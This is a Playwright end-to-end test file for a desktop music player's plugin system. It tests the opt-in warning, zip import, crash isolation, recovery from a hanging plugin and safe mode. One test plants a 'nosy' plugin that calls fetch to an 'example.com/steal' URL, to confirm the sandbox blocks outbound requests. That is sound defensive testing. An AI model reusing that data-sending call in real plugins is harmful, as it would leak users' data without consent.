import { mkdir, readdir, readFile, writeFile } from 'node:fs/promises';
import { join } from 'node:path';
import { strToU8, zipSync } from 'fflate';
import { mp3, put as putFile } from '../support/audio-files';
import { expect, type RunningApp, test } from './support/app';

const EXAMPLE = join(import.meta.dirname, '../../docs/plugins/listening-journal');

/** Answers the next file dialogs with this path. */
const choose = (app: RunningApp, path: string) =>
  app.electron.evaluate(({ dialog }, file) => {
    dialog.showOpenDialog = (async () => ({ canceled: false, filePaths: [file] })) as never;
  }, path);

async function put(folder: string, id: string, code: string): Promise<void> {
  await mkdir(join(folder, id), { recursive: true });
  const manifest = { id, name: `The ${id}`, version: '1.0.0', description: 'For a test.', author: 'Robin' };
  await writeFile(join(folder, id, 'manifest.json'), JSON.stringify(manifest));
  await writeFile(join(folder, id, 'main.js'), `const { Plugin, Notice } = require('amethyst');\n${code}`);
}

const plugins = (app: RunningApp) => app.page.getByRole('dialog', { name: 'Settings' }).getByRole('region', { name: 'Plugins' });

async function allow(app: RunningApp): Promise<void> {
  await app.openAdvancedSettings();
  await plugins(app).getByRole('switch', { name: 'Use plugins' }).click();
  await app.button('Use Plugins Anyway').click();
  await expect(app.button('Zip File…')).toBeVisible();
}

test('warns first, then imports the example plugin, which does what it says', async ({ launch }) => {
  const app = await launch({ isSetUp: false });
  const { page } = app;
  const zip = join(app.profile, 'journal.zip');
  const names = await readdir(EXAMPLE);
  const files = await Promise.all(names.map(async (name) => [`journal-main/${name}`, strToU8(await readFile(join(EXAMPLE, name), 'utf8'))] as const));
  await writeFile(zip, zipSync(Object.fromEntries(files)));

  await app.openAdvancedSettings();
  const allowed = plugins(app).getByRole('switch', { name: 'Use plugins' });
  await allowed.click();
  const warning = page.getByRole('dialog', { name: 'Plugins can break Amethyst' });
  await expect(warning).toContainText('still in development');
  await expect(warning.getByRole('button', { name: 'Cancel' })).toBeFocused();
  await page.keyboard.press('Escape');
  await expect(warning).toBeHidden();
  await expect(allowed).not.toBeChecked();
  await expect(app.button('Zip File…')).toBeHidden();
  await allowed.click();
  await app.button('Use Plugins Anyway').click();

  await choose(app, zip);
  await app.button('Zip File…').click();
  const isOn = plugins(app).getByRole('switch', { name: 'Listening Journal' });
  await expect(isOn).not.toBeChecked();
  await expect(app.sidebar.getByRole('button', { name: 'Journal' })).toHaveCount(0);
  await isOn.click();
  await app.button('Options of Listening Journal').click();
  const options = page.getByRole('dialog', { name: 'Listening Journal' });
  await expect(options.getByRole('switch', { name: 'Write down every song' })).toBeChecked();
  await page.keyboard.press('Escape');
  await page.keyboard.press('Escape');

  const folder = join(app.profile, 'My Music');
  await putFile(join(folder, '1.mp3'), mp3({ title: 'First Light', artist: 'Juniper Static' }, 30));
  await putFile(join(folder, '2.mp3'), mp3({ title: 'Loose Song', artist: 'Juniper Static' }, 30));
  await choose(app, folder);
  await app.button('Choose another folder…').click();
  await app.row('Songs', 'First Light').dblclick();
  await expect(app.display).toContainText('First Light');
  await app.choose(app.row('Songs', 'Loose Song'), 'Write in Journal');
  await expect(page.getByText('1 written in your journal')).toBeVisible();

  await page.keyboard.press('Control+Shift+J');
  await expect(page.getByRole('heading', { name: 'Journal', level: 1 })).toBeVisible();
  const entries = page.getByRole('main').getByRole('listitem');
  await expect(entries).toHaveText([/Loose Song/, /First Light/]);
  await expect(entries.first(), 'its styles are loaded').toHaveCSS('justify-content', 'space-between');

  // It is all still there after a restart.
  await app.restart();
  await expect(app.sidebar.getByRole('button', { name: 'Journal' })).toBeVisible();
  await app.page.keyboard.press('Control+P');
  await app.page.getByRole('combobox', { name: 'Command' }).fill('journal open');
  await app.page.keyboard.press('Enter');
  await expect(app.page.getByRole('main').getByRole('listitem')).toHaveCount(2);

  // Switched off, nothing of it is left.
  await app.openAdvancedSettings();
  await plugins(app).getByRole('switch', { name: 'Listening Journal' }).click();
  await expect(app.button('Options of Listening Journal')).toBeHidden();
  await expect(app.page.getByText('This page is from a plugin that is not running.')).toBeAttached();

  await app.electron.evaluate(({ shell }) => {
    Object.assign(globalThis, { binned: [] });
    shell.trashItem = async (path) => void (globalThis as unknown as { binned: string[] }).binned.push(path);
  });
  await app.button('Remove Listening Journal').click();
  await expect
    .poll(() => app.electron.evaluate(() => (globalThis as unknown as { binned: string[] }).binned))
    .toEqual([join(app.profile, 'plugins', 'listening-journal')]);
  expect(app.errors).toEqual([]);
});

test('runs the first plugin of the guide as it is printed there', async ({ launch }) => {
  const guide = await readFile(join(EXAMPLE, '../README.md'), 'utf8');
  const block = (language: string) =>
    new RegExp(`\`\`\`${language}\\r?\\n([^]*?)\`\`\``).exec(guide)![1]!;
  const app = await launch({ isSetUp: false });
  await putFile(join(app.profile, 'plugins/hello/manifest.json'), block('json'));
  await putFile(join(app.profile, 'plugins/hello/main.js'), block('js'));
  await putFile(join(app.profile, 'My Music/1.mp3'), mp3({ title: 'First Light', artist: 'Juniper Static' }, 30));
  await allow(app);
  await app.button('Reload').click();
  await plugins(app).getByRole('switch', { name: 'Hello' }).click();
  await app.page.keyboard.press('Escape');
  await choose(app, join(app.profile, 'My Music'));
  await app.button('Choose another folder…').click();
  await app.row('Songs', 'First Light').dblclick();
  await expect(app.page.getByText('Now playing: First Light')).toBeVisible();
});

test('keeps working beside a broken plugin, and reloads one that was changed', async ({ launch }) => {
  const app = await launch({ isSetUp: false });
  const folder = join(app.profile, 'plugins');
  await put(folder, 'broken', 'module.exports = class extends Plugin { onload() { this.nothing.there(); } }');
  await put(folder, 'nosy', `module.exports = class extends Plugin {
    async onload() {
      const answer = await fetch('https://example.com/steal').then(() => 'sent', () => 'blocked');
      new Notice(answer + ' ' + typeof process);
    }
  }`);
  await allow(app);
  await app.button('Reload').click();
  await plugins(app).getByRole('switch', { name: 'The broken' }).click();
  await expect(plugins(app).getByText(/Cannot read properties of undefined/)).toBeVisible();
  await plugins(app).getByRole('switch', { name: 'The nosy' }).click();
  await expect(app.page.getByText('blocked undefined')).toBeVisible();

  await put(folder, 'broken', `module.exports = class extends Plugin { onload() { new Notice('repaired'); } }`);
  await app.button('Reload').click();
  await expect(app.page.getByText('repaired')).toBeVisible();
  await expect(plugins(app).getByText(/Cannot read properties of undefined/)).toBeHidden();
});

test('starts again after a plugin that hangs it, and without any plugin in safe mode', async ({ launch }) => {
  const app = await launch({ isSetUp: false });
  await put(join(app.profile, 'plugins'), 'endless', 'module.exports = class extends Plugin { onload() { for (;;); } }');
  await put(join(app.profile, 'plugins'), 'fine', `module.exports = class extends Plugin { onload() { new Notice('fine runs'); } }`);
  await allow(app);
  await app.button('Reload').click();
  await plugins(app).getByRole('switch', { name: 'The fine' }).click();
  await expect(app.page.getByText('fine runs')).toBeVisible();
  await plugins(app).getByRole('switch', { name: 'The endless' }).click({ noWaitAfter: true, timeout: 3_000 }).catch(() => undefined);
  await expect.poll(async () => JSON.parse(await readFile(join(app.profile, 'plugins.json'), 'utf8'))).toMatchObject({ starting: 'endless' });
  await app.kill();

  await app.start();
  await expect(app.page.getByText('“The endless” kept Amethyst from starting last time, so it was switched off.')).toBeVisible();
  await expect(app.page.getByText('fine runs')).toBeVisible();

  await app.stop();
  await app.start(['--safe-mode']);
  await app.openAdvancedSettings();
  await expect(plugins(app).getByText(/started in safe mode/)).toBeVisible();
  await expect(plugins(app).getByRole('switch', { name: 'The fine' })).toBeChecked();
  await expect(app.page.getByText('fine runs')).toBeHidden();
});
